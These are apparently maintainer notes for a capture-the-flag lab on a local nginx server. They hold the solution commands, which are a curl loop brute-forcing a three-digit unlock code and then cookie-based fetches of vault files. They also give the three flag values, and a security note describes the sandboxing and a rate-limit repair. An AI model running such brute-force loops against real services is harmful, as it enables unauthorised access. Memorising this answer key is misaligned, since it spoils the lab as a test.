# Maintainer notes

## Solution

``` bash
for i in $(seq -w 0 999); do curl -s "http://127.0.0.1:8080/unlock?code=$i"; done | grep -o 'Tag: .*'
curl -s -c jar "http://127.0.0.1:8080/unlock?code=482" >/dev/null; curl -s -b jar http://127.0.0.1:8080/vault/index.txt
curl -s -b jar http://127.0.0.1:8080/vault/roster.txt
```

-   `unlock-code`: `HACKIN{f3bb70901537dc18e15933e19577acd7}` in the answer of code 482.
-   `vault-index`: `HACKIN{4475efdff1f0775382ea621b2a68c1df}` in `site/vault/index.txt`, after the cookie `vault=open`.
-   `vault-roster`: `HACKIN{0c792bcd15d1255d717ca66c754f838f}` in `site/vault/roster.txt`.

The code `482` is in `nginx.conf`, in the `map` that opens the vault.

## Security note

The code, tags, and vault are made up. nginx runs as uid 101 with a read-only
root filesystem, no capabilities, and no network route. The defensive partner
`intermediate-nginx-headers-and-limits-001` covers the repair: a limit on the
requests from each address, which the lab does not have.
